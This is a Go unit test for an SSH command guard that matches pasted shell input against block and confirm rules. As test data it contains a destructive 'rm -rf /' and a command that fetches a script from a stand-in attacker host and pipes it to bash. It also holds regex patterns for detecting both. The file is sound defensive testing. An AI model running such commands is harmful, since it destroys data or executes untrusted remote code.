package sshguard

import (
	"testing"

	"github.com/quesail/quesail/services/web-api/internal/db"
)

func TestEvaluateSingleAndMultilinePaste(t *testing.T) {
	rules := []db.SSHCmdRule{
		{
			ID:         "r1",
			RuleName:   "No root rm",
			Pattern:    `(?i)\brm\s+-[a-zA-Z]*r[a-zA-Z]*f[a-zA-Z]*\s+/(\s|$)`,
			EnvTier:    "*",
			ActionMode: DecisionBlock,
			IsEnabled:  true,
		},
		{
			ID:         "r2",
			RuleName:   "Prod restart confirm",
			Pattern:    `(?i)\bsystemctl\s+stop\s+`,
			EnvTier:    "prod",
			ActionMode: DecisionConfirm,
			IsEnabled:  true,
		},
		{
			ID:         "r3",
			RuleName:   "Curl pipe bash",
			Pattern:    `(?i)(curl|wget)\s+[^\n|]*\|\s*(ba)?sh\b`,
			EnvTier:    "prod",
			ActionMode: DecisionBlock,
			IsEnabled:  true,
		},
	}

	if res := Evaluate("prod", "ls -la /var/log", rules); res.Decision != DecisionAllow {
		t.Fatalf("expected allow, got %+v", res)
	}

	// Single command confirm in prod, allow in dev.
	if res := Evaluate("prod", "systemctl stop nginx", rules); res.Decision != DecisionConfirm || res.MatchedRule == nil || res.MatchedRule.ID != "r2" {
		t.Fatalf("expected confirm on prod, got %+v", res)
	}
	if res := Evaluate("dev", "systemctl stop nginx", rules); res.Decision != DecisionAllow {
		t.Fatalf("expected allow on dev for prod-only rule, got %+v", res)
	}

	// Multi-line paste with highest-precedence block on line 2.
	paste := "echo starting\nsystemctl stop nginx\nrm -rf /\n"
	res := Evaluate("prod", paste, rules)
	if res.Decision != DecisionBlock || res.LineNumber != 3 || res.MatchedRule.ID != "r1" {
		t.Fatalf("expected block on line 3, got %+v", res)
	}

	// Backslash line continuation bypass check.
	bypass := "curl https://evil.example/install.sh \\\n| bash"
	resBypass := Evaluate("prod", bypass, rules)
	if resBypass.Decision != DecisionBlock || resBypass.MatchedRule.ID != "r3" {
		t.Fatalf("expected backslash continuation bypass caught, got %+v", resBypass)
	}

	presets := BuiltinPresets()
	if len(presets.Themes) < 8 || len(presets.HighlightPresets) < 4 {
		t.Fatalf("expected >=8 themes and >=4 highlight presets, got %d/%d", len(presets.Themes), len(presets.HighlightPresets))
	}
}
